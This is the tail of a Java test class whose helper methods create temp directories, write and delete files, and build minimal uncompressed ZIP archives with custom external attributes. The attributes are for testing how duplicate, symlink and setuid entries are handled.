    }

    private static void check(boolean cond, String message) {
        checks++;
        if (!cond) throw new AssertionError(message);
    }

    private static File tempDir(String prefix) throws IOException {
        File f = Files.createTempDirectory(prefix).toFile();
        return f;
    }

    private static void write(File f, String text) throws IOException {
        File parent = f.getParentFile();
        if (parent != null && !parent.exists()) parent.mkdirs();
        FileOutputStream out = new FileOutputStream(f);
        try {
            out.write(text.getBytes(StandardCharsets.UTF_8));
        } finally {
            out.close();
        }
    }

    private static void deleteTree(File f) {
        if (f == null) return;
        if (f.isDirectory()) {
            File[] cs = f.listFiles();
            if (cs != null) for (File c : cs) deleteTree(c);
        }
        f.delete();
    }

    private static final class ZEntry {
        final String name;
        final byte[] data;
        final int extAttrs;
        ZEntry(String name, byte[] data, int extAttrs) {
            this.name = name;
            this.data = data;
            this.extAttrs = extAttrs;
        }
    }

    /** 生成最小 STORED ZIP，便于测试 duplicate/符号链接/setuid 等外部属性。 */
    private static void writeRawZip(File file, List<ZEntry> entries) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        List<Long> offsets = new ArrayList<Long>();
        List<Long> crcs = new ArrayList<Long>();
        for (ZEntry e : entries) {
            offsets.add((long) out.size());
            byte[] name = e.name.getBytes(StandardCharsets.UTF_8);
            CRC32 crc = new CRC32();
            crc.update(e.data);
            crcs.add(crc.getValue());
            le32(out, 0x04034b50L);
            le16(out, 20);
            le16(out, 0);
            le16(out, 0);
            le16(out, 0);
            le16(out, 0);
            le32(out, crc.getValue());
            le32(out, e.data.length);
            le32(out, e.data.length);
            le16(out, name.length);
            le16(out, 0);
            out.write(name);
            out.write(e.data);
        }
        long cdStart = out.size();
        for (int i = 0; i < entries.size(); i++) {
            ZEntry e = entries.get(i);
            byte[] name = e.name.getBytes(StandardCharsets.UTF_8);
            le32(out, 0x02014b50L);
            le16(out, (3 << 8) | 20);
            le16(out, 20);
            le16(out, 0);
            le16(out, 0);
            le16(out, 0);
            le16(out, 0);
            le32(out, crcs.get(i));
            le32(out, e.data.length);
            le32(out, e.data.length);
            le16(out, name.length);
            le16(out, 0);
            le16(out, 0);
            le16(out, 0);
            le16(out, 0);
            le32(out, e.extAttrs & 0xffffffffL);
            le32(out, offsets.get(i));
            out.write(name);
        }
        long cdSize = out.size() - cdStart;
        le32(out, 0x06054b50L);
        le16(out, 0);
        le16(out, 0);
        le16(out, entries.size());
        le16(out, entries.size());
        le32(out, cdSize);
        le32(out, cdStart);
        le16(out, 0);
        FileOutputStream fos = new FileOutputStream(file);
        try {
            fos.write(out.toByteArray());
        } finally {
            fos.close();
        }
    }

    private static void le16(ByteArrayOutputStream out, int v) {
        out.write(v & 0xff);
        out.write((v >>> 8) & 0xff);
    }

    private static void le32(ByteArrayOutputStream out, long v) {
        out.write((int) (v & 0xff));
        out.write((int) ((v >>> 8) & 0xff));
        out.write((int) ((v >>> 16) & 0xff));
        out.write((int) ((v >>> 24) & 0xff));
    }
}
